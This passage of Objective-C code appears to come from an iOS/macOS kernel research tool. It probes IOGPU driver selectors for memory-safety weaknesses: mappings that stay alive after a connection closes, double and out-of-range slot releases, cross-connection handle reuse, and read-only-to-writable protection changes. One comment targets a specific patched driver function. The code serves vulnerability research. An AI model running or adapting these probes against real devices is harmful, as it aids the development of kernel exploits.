                if (mapExactPost && mapVa) KPDeallocateIfSameObj(mapVa, 0x4000, mapObjPre);
                if (remExactPost && remVa) KPDeallocateIfSameObj(remVa, 0x4000, remObjPre);
                if (mePort != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), mePort);
                if (postExact && r13_1 != KERN_SUCCESS) KPDeallocateIfSameObj(origVa, 0x4000, origObjPre);
            }

            // Cross-connection sel[13] isolation + IOServiceClose shmem slot reuse check
            kp_io_connect_t gpuConnCross = 0;
            if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &gpuConnCross) == KERN_SUCCESS && gpuConnCross) {
                uint64_t cxArgs[2] = { 0x4000, 0 }, cxOut[2] = {0}; size_t cxSz = sizeof(cxOut);
                if (io->callMethod(gpuConn, 12, cxArgs, 2, NULL, 0, NULL, NULL, cxOut, &cxSz) == KERN_SUCCESS && cxOut[0]) {
                    vm_address_t cxVa = (vm_address_t)cxOut[0];
                    uint32_t cxObjPre = 0, cxObjPost = 0;
                    KPQueryRegionTopObjID(cxVa, &cxObjPre, NULL);
                    uint64_t cxHi = cxOut[1] >> 32;
                    kern_return_t cx13 = io->callMethod(gpuConnCross, 13, &cxHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                    BOOL stillSame = (KPQueryRegionTopObjID(cxVa, &cxObjPost, NULL) && cxObjPost == cxObjPre);
                    [report appendFormat:@"  IOGPU crossConn sel13(hi=0x%llx): kr=0x%x stillMapped=%d\n", cxHi, cx13, (int)stillSame];
                    kern_return_t cxRelKr = stillSame ? io->callMethod(gpuConn, 13, &cxHi, 1, NULL, 0, NULL, NULL, NULL, NULL) : cx13;
                    if (cxRelKr != KERN_SUCCESS) KPDeallocateIfSameObj(cxVa, 0x4000, cxObjPre);
                }
                io->serviceClose(gpuConnCross);
            }

            [KPLog.shared append:@"[iokit.selectors] IOGPU closeAlias start"];
            kp_io_connect_t c1Conn = 0;
            if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &c1Conn) == KERN_SUCCESS && c1Conn) {
                uint64_t c1Args[2] = { 0x4000, 0 }, c1Out[2] = {0}; size_t c1Sz = sizeof(c1Out);
                if (io->callMethod(c1Conn, 12, c1Args, 2, NULL, 0, NULL, NULL, c1Out, &c1Sz) == KERN_SUCCESS && c1Out[0]) {
                    vm_address_t c1Va = (vm_address_t)c1Out[0];
                    uint64_t c1Hi = c1Out[1] >> 32;
                    KPSafeWriteU8(c1Va, 0, 0x3C);
                    uint32_t c1ObjPre = 0; KPQueryRegionTopObjID(c1Va, &c1ObjPre, NULL);
                    mach_port_t c1Me = MACH_PORT_NULL; memory_object_size_t c1MeSz = 0x4000;
                    kern_return_t c1MeKr = makeEntryFn ? makeEntryFn(mach_task_self(), &c1MeSz, (memory_object_offset_t)c1Va, VM_PROT_READ | VM_PROT_WRITE, &c1Me, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                    vm_address_t c1Al = 0;
                    kern_return_t c1AlKr = (c1MeKr == KERN_SUCCESS && c1Me != MACH_PORT_NULL && vmMapFn) ?
                        vmMapFn(mach_task_self(), &c1Al, 0x4000, 0, VM_FLAGS_ANYWHERE, c1Me, 0, FALSE, VM_PROT_READ | VM_PROT_WRITE, VM_PROT_READ | VM_PROT_WRITE, VM_INHERIT_NONE) : KERN_INVALID_ARGUMENT;
                    uint32_t c1AlObj = 0;
                    if (c1AlKr == KERN_SUCCESS && c1Al) KPQueryRegionTopObjID(c1Al, &c1AlObj, NULL);
                    io->serviceClose(c1Conn);

                    uint32_t c1ObjPost = 0; BOOL c1Alive = (KPQueryRegionTopObjID(c1Va, &c1ObjPost, NULL) && c1ObjPost == c1ObjPre);
                    uint8_t c1AlB0 = 0;
                    if (c1AlKr == KERN_SUCCESS && c1Al) KPSafeReadU8(c1Al, 0, &c1AlB0);
                    uint8_t c1AlB1 = 0;
                    if (c1Alive) {
                        KPSafeWriteU8(c1Va, 1, 0x7E);
                        if (c1AlKr == KERN_SUCCESS && c1Al) KPSafeReadU8(c1Al, 1, &c1AlB1);
                    }
                    kp_io_connect_t c2Conn = 0;
                    uint64_t c2Hi = 0; uint32_t c2Obj = 0; uint8_t c2B0 = 0;
                    if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &c2Conn) == KERN_SUCCESS && c2Conn) {
                        uint64_t c2Out[2] = {0}; size_t c2Sz = sizeof(c2Out);
                        if (io->callMethod(c2Conn, 12, c1Args, 2, NULL, 0, NULL, NULL, c2Out, &c2Sz) == KERN_SUCCESS && c2Out[0]) {
                            c2Hi = c2Out[1] >> 32;
                            KPQueryRegionTopObjID((vm_address_t)c2Out[0], &c2Obj, NULL);
                            KPSafeReadU8((vm_address_t)c2Out[0], 0, &c2B0);
                            kern_return_t c2RelKr = io->callMethod(c2Conn, 13, &c2Hi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                            if (c2RelKr != KERN_SUCCESS) KPDeallocateIfSameObj((vm_address_t)c2Out[0], 0x4000, c2Obj);
                        }
                        io->serviceClose(c2Conn);
                    }
                    [report appendFormat:@"  IOGPU closeAlias: c1Hi=0x%llx c1Alive=%d alKr=0x%x(b0=0x%02x,b1=0x%02x) -> c2Hi=0x%llx(sameObj=%d,b0=0x%02x)\n",
                     c1Hi, (int)c1Alive, c1AlKr, c1AlB0, c1AlB1, c2Hi, (int)(c2Obj && c2Obj == c1ObjPre), c2B0];
                    if (c1AlKr == KERN_SUCCESS && c1Al) KPDeallocateIfSameObj(c1Al, 0x4000, c1AlObj);
                    if (c1Me != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), c1Me);
                    if (c1Alive) KPDeallocateIfSameObj(c1Va, 0x4000, c1ObjPre);
                } else {
                    io->serviceClose(c1Conn);
                }
            }

            // Test sel[12] RO (arg1=2) max_protection, vm_protect(RW) and mem_entry(RW), plus sel[28]->sel[34]/sel[41]/sel[32]/sel[33]
            uint64_t roArgs[2] = { 0x4000, 2 }, roOut[2] = {0}; size_t roSz = sizeof(roOut);
            kern_return_t roKr = io->callMethod(gpuConn, 12, roArgs, 2, NULL, 0, NULL, NULL, roOut, &roSz);
            if (roKr == KERN_SUCCESS && roOut[0]) {
                uint32_t roObjPre = 0;
                KPQueryRegionTopObjID((vm_address_t)roOut[0], &roObjPre, NULL);
                vm_address_t rba = (vm_address_t)roOut[0]; vm_size_t rbs = 0;
                vm_region_basic_info_data_64_t rbi = {0}; mach_msg_type_number_t rbc = VM_REGION_BASIC_INFO_COUNT_64; mach_port_t rbo = MACH_PORT_NULL;
                vm_region_64(mach_task_self(), &rba, &rbs, VM_REGION_BASIC_INFO_64, (vm_region_info_t)&rbi, &rbc, &rbo);
                if (rbo != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), rbo);
                kern_return_t vpRw = vm_protect(mach_task_self(), (vm_address_t)roOut[0], 0x4000, FALSE, VM_PROT_READ | VM_PROT_WRITE);
                mach_port_t roMe = MACH_PORT_NULL; memory_object_size_t roMeSz = 0x4000;
                kern_return_t roMeRw = makeEntryFn ? makeEntryFn(mach_task_self(), &roMeSz, (memory_object_offset_t)roOut[0], VM_PROT_READ | VM_PROT_WRITE, &roMe, MACH_PORT_NULL) : KERN_INVALID_ARGUMENT;
                if (roMe != MACH_PORT_NULL) mach_port_deallocate(mach_task_self(), roMe);
                uint64_t roHi = roOut[1] >> 32;
                kern_return_t ro13Kr = io->callMethod(gpuConn, 13, &roHi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                if (ro13Kr != KERN_SUCCESS) KPDeallocateIfSameObj((vm_address_t)roOut[0], 0x4000, roObjPre);
                [report appendFormat:@"  IOGPU sel12(RO arg1=2): prot=0x%x/0x%x vm_protect_rw=0x%x me_rw=0x%x\n",
                 rbi.protection, rbi.max_protection, vpRw, roMeRw];
            }
            uint64_t tok28Out[2] = {0}; uint32_t tok28Cnt = 2;
            kern_return_t t28Kr = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, tok28Out, &tok28Cnt, NULL, NULL);
            if (t28Kr == KERN_SUCCESS) {
                uint64_t tIdx = tok28Out[0], tId = tok28Out[1];
                kern_return_t k34_id = io->callMethod(gpuConn, 34, &tId, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k34_ix = io->callMethod(gpuConn, 34, &tIdx, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41_id = io->callMethod(gpuConn, 41, &tId, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41_ix = io->callMethod(gpuConn, 41, &tIdx, 1, NULL, 0, NULL, NULL, NULL, NULL);
                kern_return_t k41_2 = io->callMethod(gpuConn, 41, tok28Out, 2, NULL, 0, NULL, NULL, NULL, NULL);
                uint64_t tok28Next[2] = {0}; uint32_t tok28NextCnt = 2;
                kern_return_t t28b = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, tok28Next, &tok28NextCnt, NULL, NULL);
                uint64_t s32In[2] = { tId, 0 }, s32Out[2] = {0}; uint32_t s32Cnt = 2;
                kern_return_t k32_t = io->callMethod(gpuConn, 32, s32In, 2, NULL, 0, s32Out, &s32Cnt, NULL, NULL);
                kern_return_t k33_t = io->callMethod(gpuConn, 33, s32In, 2, NULL, 0, NULL, NULL, NULL, NULL);
                [report appendFormat:@"  IOGPU sel28->34/41: tok=[0x%llx,0x%llx] next=0x%x[0x%llx,0x%llx] s34=(id=0x%x,ix=0x%x) s41=(id=0x%x,ix=0x%x,2sc=0x%x) s32=0x%x s33=0x%x\n",
                 tIdx, tId, t28b, tok28Next[0], tok28Next[1], k34_id, k34_ix, k41_id, k41_ix, k41_2, k32_t, k33_t];
            }

            // Test sel[28] slot recycling across sel[41](idx) vs sel[41](tok), double-sel[41], out-of-range, and crossConn
            uint64_t cycA[2] = {0}, cycB[2] = {0}, cycC[2] = {0};
            uint32_t cycACnt = 2, cycBCnt = 2, cycCCnt = 2;
            kern_return_t caKr = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, cycA, &cycACnt, NULL, NULL);
            kern_return_t r41Idx1 = (caKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 41, &cycA[0], 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            kern_return_t r41Idx2 = (caKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 41, &cycA[0], 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            kern_return_t cbKr = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, cycB, &cycBCnt, NULL, NULL);
            kern_return_t r41Tok1 = (cbKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 41, &cycB[1], 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            kern_return_t r41Tok2 = (cbKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 41, &cycB[1], 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            kern_return_t ccKr = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, cycC, &cycCCnt, NULL, NULL);
            uint64_t oobIdx = 0xffffULL;
            kern_return_t r41Oob = io->callMethod(gpuConn, 41, &oobIdx, 1, NULL, 0, NULL, NULL, NULL, NULL);
            kp_io_connect_t gpuConn41 = 0;
            kern_return_t r41Cross = 0xe00002c2;
            if (io->serviceOpen(gpuSvc, mach_task_self(), 1, &gpuConn41) == KERN_SUCCESS && gpuConn41) {
                r41Cross = io->callMethod(gpuConn41, 41, &cycC[0], 1, NULL, 0, NULL, NULL, NULL, NULL);
                io->serviceClose(gpuConn41);
            }
            // Also check sel[34] with shmem handle & liveSid
            uint64_t s12ExArgs[2] = { 0x4000, 0 }, s12ExOut[2] = {0}; size_t s12ExSz = sizeof(s12ExOut);
            kern_return_t s12ExKr = io->callMethod(gpuConn, 12, s12ExArgs, 2, NULL, 0, NULL, NULL, s12ExOut, &s12ExSz);
            kern_return_t k34_sh = (s12ExKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 34, &s12ExOut[1], 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            uint64_t s34Hi = (s12ExOut[1] >> 32);
            kern_return_t k34_hi = (s12ExKr == KERN_SUCCESS) ? io->callMethod(gpuConn, 34, &s34Hi, 1, NULL, 0, NULL, NULL, NULL, NULL) : 0xe00002c2;
            uint64_t s34Sid = (uint64_t)liveSid;
            kern_return_t k34_sid = io->callMethod(gpuConn, 34, &s34Sid, 1, NULL, 0, NULL, NULL, NULL, NULL);
            if (s12ExKr == KERN_SUCCESS && s12ExOut[0]) {
                uint32_t exObj = 0; KPQueryRegionTopObjID((vm_address_t)s12ExOut[0], &exObj, NULL);
                kern_return_t ex13Kr = io->callMethod(gpuConn, 13, &s34Hi, 1, NULL, 0, NULL, NULL, NULL, NULL);
                if (ex13Kr != KERN_SUCCESS) KPDeallocateIfSameObj((vm_address_t)s12ExOut[0], 0x4000, exObj);
            }
            [report appendFormat:@"  IOGPU sel28/41 cycle: a=[0x%llx,0x%llx]->41idx(0x%x,0x%x) b=[0x%llx,0x%llx]->41tok(0x%x,0x%x) c=[0x%llx,0x%llx] oob=0x%x cross=0x%x | sel34(sh=0x%x,hi=0x%x,sid=0x%x)\n",
             cycA[0], cycA[1], r41Idx1, r41Idx2, cycB[0], cycB[1], r41Tok1, r41Tok2, cycC[0], cycC[1], r41Oob, r41Cross, k34_sh, k34_hi, k34_sid];

            // Extended IOGPU t=1 struct sizes + scalar+struct combinations + sel[8] payload check
            NSMutableArray<NSString *> *extGpuHits = [NSMutableArray array];
            size_t extSizes[] = { 4, 8, 12, 20, 36, 40, 56, 72, 104, 112, 144, 160, 192, 320, 512 };
            struct { uint32_t sc; size_t st; } extOut[] = { {0,0}, {1,0}, {2,0}, {0,16}, {0,64}, {0,128}, {0,256} };
            uint8_t extIn[512] = {0};
            if (liveSid) memcpy(extIn, &liveSid, sizeof(liveSid));
            memcpy(extIn + 8, &g28a[1], sizeof(uint64_t));
            uint64_t mixSc[2] = { (uint64_t)liveSid, g28a[1] };
            size_t mixStSizes[] = { 32, 64, 96 };
            for (uint32_t sel = 0; sel <= 55; sel++) {
                if (sel == 12 || sel == 13 || sel == 28 || sel == 34 || sel == 41) continue;
                BOOL hit = NO;
                for (size_t si = 0; si < sizeof(extSizes) / sizeof(extSizes[0]) && !hit; si++) {
                    for (size_t oi = 0; oi < sizeof(extOut) / sizeof(extOut[0]); oi++) {
                        uint64_t ob[4] = {0}; uint8_t sb[256] = {0};
                        uint32_t oc = extOut[oi].sc; size_t stc = extOut[oi].st;
                        kern_return_t r = io->callMethod(gpuConn, sel, NULL, 0, extIn, extSizes[si],
                                                         oc ? ob : NULL, oc ? &oc : NULL,
                                                         stc ? sb : NULL, stc ? &stc : NULL);
                        if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                            [extGpuHits addObject:[NSString stringWithFormat:@"%u(st%zu)=0x%x(sc=%u,st=%zu)", sel, extSizes[si], r, oc, stc]];
                            hit = YES; break;
                        }
                    }
                }
                for (uint32_t scCnt = 1; scCnt <= 2 && !hit; scCnt++) {
                    for (size_t mi = 0; mi < sizeof(mixStSizes) / sizeof(mixStSizes[0]) && !hit; mi++) {
                        for (size_t oi = 0; oi < sizeof(extOut) / sizeof(extOut[0]); oi++) {
                            uint64_t ob[4] = {0}; uint8_t sb[256] = {0};
                            uint32_t oc = extOut[oi].sc; size_t stc = extOut[oi].st;
                            kern_return_t r = io->callMethod(gpuConn, sel, mixSc, scCnt, extIn, mixStSizes[mi],
                                                             oc ? ob : NULL, oc ? &oc : NULL,
                                                             stc ? sb : NULL, stc ? &stc : NULL);
                            if (r != (kern_return_t)0xe00002c7 && r != (kern_return_t)0xe00002c2) {
                                [extGpuHits addObject:[NSString stringWithFormat:@"%u(%usc+st%zu)=0x%x(sc=%u,st=%zu)", sel, scCnt, mixStSizes[mi], r, oc, stc]];
                                hit = YES; break;
                            }
                        }
                    }
                }
            }
            uint8_t s8ZeroIn[96] = {0}, s8ZeroOut[128] = {0}; size_t s8ZeroSz = sizeof(s8ZeroOut);
            kern_return_t kr8z = io->callMethod(gpuConn, 8, NULL, 0, s8ZeroIn, sizeof(s8ZeroIn), NULL, NULL, s8ZeroOut, &s8ZeroSz);
            uint8_t s8TokIn[96] = {0}, s8TokOut[128] = {0}; size_t s8TokSz = sizeof(s8TokOut);
            memcpy(s8TokIn, &g28a[1], sizeof(uint64_t));
            kern_return_t kr8t = io->callMethod(gpuConn, 8, NULL, 0, s8TokIn, sizeof(s8TokIn), NULL, NULL, s8TokOut, &s8TokSz);
            uint64_t s32IdxIn[2] = { g28a[0], 0 }, s32IdxOut[2] = {0}; uint32_t s32IdxCnt = 2;
            kern_return_t kr32idx = io->callMethod(gpuConn, 32, s32IdxIn, 2, NULL, 0, s32IdxOut, &s32IdxCnt, NULL, NULL);
            kern_return_t kr33idx = io->callMethod(gpuConn, 33, s32IdxIn, 2, NULL, 0, NULL, NULL, NULL, NULL);
            NSMutableArray<NSString *> *s8Sweep = [NSMutableArray array];
            for (size_t s8sz = 8; s8sz <= 256; s8sz += 8) {
                uint8_t s8Buf[256] = {0}, s8OutB[128] = {0}; size_t s8OutSz = sizeof(s8OutB);
                memcpy(s8Buf, &g28a[1], sizeof(uint64_t));
                kern_return_t r8 = io->callMethod(gpuConn, 8, NULL, 0, s8Buf, s8sz, NULL, NULL, s8OutB, &s8OutSz);
                if (r8 != (kern_return_t)0xe00002c2 && r8 != (kern_return_t)0xe00002c7) {
                    [s8Sweep addObject:[NSString stringWithFormat:@"%zu=0x%x(o%zu)", s8sz, r8, s8OutSz]];
                }
            }
            NSMutableArray<NSString *> *scHits = [NSMutableArray array];
            uint32_t scTargets[] = { 32, 33, 34, 42, 54 };
            uint64_t scArgs[6] = { g28a[1], g28a[0], (uint64_t)liveSid, 0, 0, 0 };
            for (size_t ti = 0; ti < sizeof(scTargets) / sizeof(scTargets[0]); ti++) {
                for (uint32_t nsc = 0; nsc <= 6; nsc++) {
                    uint64_t ob2[4] = {0}; uint32_t oc2 = 4;
                    kern_return_t rsc = io->callMethod(gpuConn, scTargets[ti], nsc ? scArgs : NULL, nsc, NULL, 0, ob2, &oc2, NULL, NULL);
                    if (rsc != (kern_return_t)0xe00002c2 && rsc != (kern_return_t)0xe00002c7) {
                        [scHits addObject:[NSString stringWithFormat:@"s%u(%u)=0x%x(oc=%u)", scTargets[ti], nsc, rsc, oc2]];
                    }
                }
            }
            [report appendFormat:@"  IOGPU extShapes: [%@] | sel8(z=0x%x,tok=0x%x) sel32idx=0x%x sel33idx=0x%x | sel8_sz=[%@] sc_sweep=[%@]\n",
             extGpuHits.count ? [extGpuHits componentsJoinedByString:@","] : @"none", kr8z, kr8t, kr32idx, kr33idx,
             s8Sweep.count ? [s8Sweep componentsJoinedByString:@","] : @"none",
             scHits.count ? [scHits componentsJoinedByString:@","] : @"none"];
        }

        NSMutableArray<NSString *> *gpuUcHits = [NSMutableArray array];
        for (uint32_t ut = 0; ut <= 64; ut++) {
            kp_io_connect_t uConn = 0;
            kern_return_t uKr = io->serviceOpen(gpuSvc, mach_task_self(), ut, &uConn);
            if (uKr == KERN_SUCCESS && uConn) {
                kern_return_t acKr = io->addClient ? io->addClient(uConn, gpuConn) : (kern_return_t)0xe00002c7;
                [gpuUcHits addObject:[NSString stringWithFormat:@"t%u=0x0(add=0x%x)", ut, acKr]];
                io->serviceClose(uConn);
            } else if (uKr != (kern_return_t)0xe00002c7) {
                [gpuUcHits addObject:[NSString stringWithFormat:@"t%u=0x%x", ut, uKr]];
            }
        }
        NSMutableArray<NSString *> *gpuChildren = [NSMutableArray array];
        if (io->getChildIterator && io->iteratorNext) {
            kp_io_object_t iter = 0;
            if (io->getChildIterator(gpuSvc, "IOService", &iter) == KERN_SUCCESS && iter) {
                kp_io_object_t child = 0;
                int guard = 0;
                while ((child = io->iteratorNext(iter)) != 0 && guard++ < 16) {
                    NSString *cCls = KPCopyIOObjectClassName(io, child);
                    if (cCls) [gpuChildren addObject:cCls];
                    io->objectRelease(child);
                }
                io->objectRelease(iter);
            }
        }
        [report appendFormat:@"  IOGPU ucTypes(0..64)=[%@] children=[%@]\n",
         gpuUcHits.count ? [gpuUcHits componentsJoinedByString:@","] : @"none",
         gpuChildren.count ? [gpuChildren componentsJoinedByString:@","] : @"none"];

        // Probe IOGPU ucType=33 (opens with 0x0): selectors (0..63), mapMemory (0..16), and addClient(t1<->t33)
        kp_io_connect_t gpu33Conn = 0;
        if (io->serviceOpen(gpuSvc, mach_task_self(), 33, &gpu33Conn) == KERN_SUCCESS && gpu33Conn) {
            NSMutableArray<NSString *> *t33Maps = [NSMutableArray array];
            if (io->mapMemory) {
                for (uint32_t mt = 0; mt <= 16; mt++) {
                    mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                    kern_return_t mkr = io->mapMemory(gpu33Conn, mt, mach_task_self(), &ma, &ms, 1);
                    if (mkr == KERN_SUCCESS && ma) {
                        [t33Maps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                        if (io->unmapMemory) io->unmapMemory(gpu33Conn, mt, mach_task_self(), ma);
                    } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                        [t33Maps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                    }
                }
            }
            NSMutableArray<NSString *> *t33Sels = [NSMutableArray array];
            for (uint32_t sel = 0; sel <= 63; sel++) {
                uint64_t sOut[4] = {0}; uint32_t oc = 4;
                kern_return_t r0 = io->callMethod(gpu33Conn, sel, NULL, 0, NULL, 0, sOut, &oc, NULL, NULL);
                if (r0 != (kern_return_t)0xe00002c7 && r0 != (kern_return_t)0xe00002c2) {
                    [t33Sels addObject:[NSString stringWithFormat:@"%u(0)=0x%x(oc=%u,v=0x%llx)", sel, r0, oc, sOut[0]]];
                    continue;
                }
                uint64_t s1 = 0;
                oc = 4;
                kern_return_t r1 = io->callMethod(gpu33Conn, sel, &s1, 1, NULL, 0, sOut, &oc, NULL, NULL);
                if (r1 != (kern_return_t)0xe00002c7 && r1 != (kern_return_t)0xe00002c2) {
                    [t33Sels addObject:[NSString stringWithFormat:@"%u(1)=0x%x(oc=%u,v=0x%llx)", sel, r1, oc, sOut[0]]];
                }
            }
            kern_return_t ac1to33 = io->addClient ? io->addClient(gpuConn, gpu33Conn) : (kern_return_t)0xe00002c7;
            kern_return_t ac33to1 = io->addClient ? io->addClient(gpu33Conn, gpuConn) : (kern_return_t)0xe00002c7;
            [report appendFormat:@"  IOGPU t=33: add=(1->33:0x%x,33->1:0x%x) map=[%@] sel(0..63)=[%@]\n",
             ac1to33, ac33to1,
             t33Maps.count ? [t33Maps componentsJoinedByString:@","] : @"none",
             t33Sels.count ? [t33Sels componentsJoinedByString:@","] : @"none"];
            io->serviceClose(gpu33Conn);
        }

        // Metal framework + command buffer commit on IOSurface-backed texture
        void *mtlFw = dlopen("/System/Library/Frameworks/Metal.framework/Metal", RTLD_LAZY);
        typedef id (*KPMtlDefaultDevFn)(void);
        KPMtlDefaultDevFn mtlCreate = mtlFw ? (KPMtlDefaultDevFn)dlsym(mtlFw, "MTLCreateSystemDefaultDevice") : NULL;
        id mtlDev = mtlCreate ? mtlCreate() : nil;
        SEL cqSel = NSSelectorFromString(@"newCommandQueue");
        id mtlQ = (mtlDev && [mtlDev respondsToSelector:cqSel]) ? ((id (*)(id, SEL))[mtlDev methodForSelector:cqSel])(mtlDev, cqSel) : nil;
        SEL seSel = NSSelectorFromString(@"newSharedEvent");
        id mtlEv = (mtlDev && [mtlDev respondsToSelector:seSel]) ? ((id (*)(id, SEL))[mtlDev methodForSelector:seSel])(mtlDev, seSel) : nil;
        Class texDescCls = NSClassFromString(@"MTLTextureDescriptor");
        SEL tex2dSel = NSSelectorFromString(@"texture2DDescriptorWithPixelFormat:width:height:mipmapped:");
        SEL newTexIoSel = NSSelectorFromString(@"newTextureWithDescriptor:iosurface:plane:");
        id mtlTex = nil;
        if (mtlDev && texDescCls && liveSurf && [texDescCls respondsToSelector:tex2dSel] && [mtlDev respondsToSelector:newTexIoSel]) {
            // MTLPixelFormatBGRA8Unorm = 80
            id desc = ((id (*)(id, SEL, NSUInteger, NSUInteger, NSUInteger, BOOL))[texDescCls methodForSelector:tex2dSel])(texDescCls, tex2dSel, 80, 64, 64, NO);
            if (desc) {
                mtlTex = ((id (*)(id, SEL, id, IOSurfaceRef, NSUInteger))[mtlDev methodForSelector:newTexIoSel])(mtlDev, newTexIoSel, desc, liveSurf, 0);
            }
        }
        BOOL cmdDone = NO;
        NSInteger cmdStatus = -1;
        SEL bufLenSel = NSSelectorFromString(@"newBufferWithLength:options:");
        id mtlBuf = (mtlDev && [mtlDev respondsToSelector:bufLenSel]) ? ((id (*)(id, SEL, NSUInteger, NSUInteger))[mtlDev methodForSelector:bufLenSel])(mtlDev, bufLenSel, 16384, 0) : nil;
        if (mtlQ && mtlBuf) {
            SEL cbSel = NSSelectorFromString(@"commandBuffer");
            SEL blitSel = NSSelectorFromString(@"blitCommandEncoder");
            SEL fillSel = NSSelectorFromString(@"fillBuffer:range:value:");
            SEL endEncSel = NSSelectorFromString(@"endEncoding");
            SEL commitSel = NSSelectorFromString(@"commit");
            SEL waitSel = NSSelectorFromString(@"waitUntilCompleted");
            SEL stSel = NSSelectorFromString(@"status");
            id cb = [mtlQ respondsToSelector:cbSel] ? ((id (*)(id, SEL))[mtlQ methodForSelector:cbSel])(mtlQ, cbSel) : nil;
            id enc = (cb && [cb respondsToSelector:blitSel]) ? ((id (*)(id, SEL))[cb methodForSelector:blitSel])(cb, blitSel) : nil;
            if (enc && [enc respondsToSelector:fillSel] && [enc respondsToSelector:endEncSel]) {
                ((void (*)(id, SEL, id, NSRange, uint8_t))[enc methodForSelector:fillSel])(enc, fillSel, mtlBuf, NSMakeRange(0, 64), 0x5E);
                ((void (*)(id, SEL))[enc methodForSelector:endEncSel])(enc, endEncSel);
            }
            if (cb && [cb respondsToSelector:commitSel]) {
                ((void (*)(id, SEL))[cb methodForSelector:commitSel])(cb, commitSel);
                if ([cb respondsToSelector:waitSel]) {
                    ((void (*)(id, SEL))[cb methodForSelector:waitSel])(cb, waitSel);
                }
                if ([cb respondsToSelector:stSel]) {
                    cmdStatus = ((NSInteger (*)(id, SEL))[cb methodForSelector:stSel])(cb, stSel);
                }
                cmdDone = YES;
            }
        }
        NSMutableArray<NSString *> *postMtlMaps = [NSMutableArray array];
        if (io->mapMemory) {
            for (uint32_t mt = 0; mt <= 16; mt++) {
                mach_vm_address_t ma = 0; mach_vm_size_t ms = 0;
                kern_return_t mkr = io->mapMemory(gpuConn, mt, mach_task_self(), &ma, &ms, 1);
                if (mkr == KERN_SUCCESS && ma) {
                    [postMtlMaps addObject:[NSString stringWithFormat:@"t%u=0x%llx(%lluB)", mt, (unsigned long long)ma, (unsigned long long)ms]];
                    if (io->unmapMemory) io->unmapMemory(gpuConn, mt, mach_task_self(), ma);
                } else if (mkr != (kern_return_t)0xe00002c7 && mkr != (kern_return_t)0xe00002c2) {
                    [postMtlMaps addObject:[NSString stringWithFormat:@"t%u=0x%x", mt, mkr]];
                }
            }
        }
        uint64_t g28c[2] = {0};
        uint32_t c28c = 2;
        kern_return_t k28c = io->callMethod(gpuConn, 28, NULL, 0, NULL, 0, g28c, &c28c, NULL, NULL);
        uint64_t m32In[2] = { g28c[1], 0 }, m32Out[2] = {0}; uint32_t m32Cnt = 2;
        kern_return_t m32kr = io->callMethod(gpuConn, 32, m32In, 2, NULL, 0, m32Out, &m32Cnt, NULL, NULL);
        kern_return_t m42kr = io->callMethod(gpuConn, 42, m32In, 2, NULL, 0, m32Out, &m32Cnt, NULL, NULL);
        [report appendFormat:@"  Metal(dev=%@ queue=%d ev=%d ioTex=%d cmd=%d(st=%ld)) postSel28=0x%x[0x%llx,0x%llx] post32=0x%x post42=0x%x postMap16=[%@]\n",
         mtlDev ? NSStringFromClass([mtlDev class]) : @"nil", mtlQ != nil, mtlEv != nil, mtlTex != nil, cmdDone, (long)cmdStatus,
         k28c, g28c[0], g28c[1], m32kr, m42kr, postMtlMaps.count ? [postMtlMaps componentsJoinedByString:@","] : @"none"];

        // Inspect IOGPU registry properties & IOConnectSetCFProperties boundary
        NSDictionary *gpuPropTest = @{ @"kp_gpu_probe": @1 };
        kern_return_t gpuSetConnKr = io->setCFProperties ? io->setCFProperties(gpuConn, (__bridge CFDictionaryRef)gpuPropTest) : (kern_return_t)0xe00002c7;
        kern_return_t gpuSetSvcKr = io->regSetCFProperties ? io->regSetCFProperties(gpuSvc, (__bridge CFDictionaryRef)gpuPropTest) : (kern_return_t)0xe00002c7;
        CFMutableDictionaryRef gpuPropsRef = NULL;
        kern_return_t gpuGetPropsKr = io->createCFProperties ? io->createCFProperties(gpuSvc, &gpuPropsRef, kCFAllocatorDefault, 0) : (kern_return_t)0xe00002c7;
        NSUInteger gpuPropsCnt = 0;
        if (gpuPropsRef) {
            id gpuObj = (__bridge id)gpuPropsRef;
            if ([gpuObj isKindOfClass:NSDictionary.class] || [gpuObj isKindOfClass:NSArray.class]) {
                gpuPropsCnt = [gpuObj count];
            }
            CFRelease(gpuPropsRef);
        }
        [report appendFormat:@"  IOGPU props: get=0x%x(cnt=%lu) setConn=0x%x setSvc=0x%x\n",
         gpuGetPropsKr, (unsigned long)gpuPropsCnt, gpuSetConnKr, gpuSetSvcKr];

        // Metal MTLResidencySet probe (IOGPUFamily 27.2->27.3 IOGPUGroupMemory::evict target)
        Class resDescCls = NSClassFromString(@"MTLResidencySetDescriptor");
        SEL newResSel = NSSelectorFromString(@"newResidencySetWithDescriptor:error:");
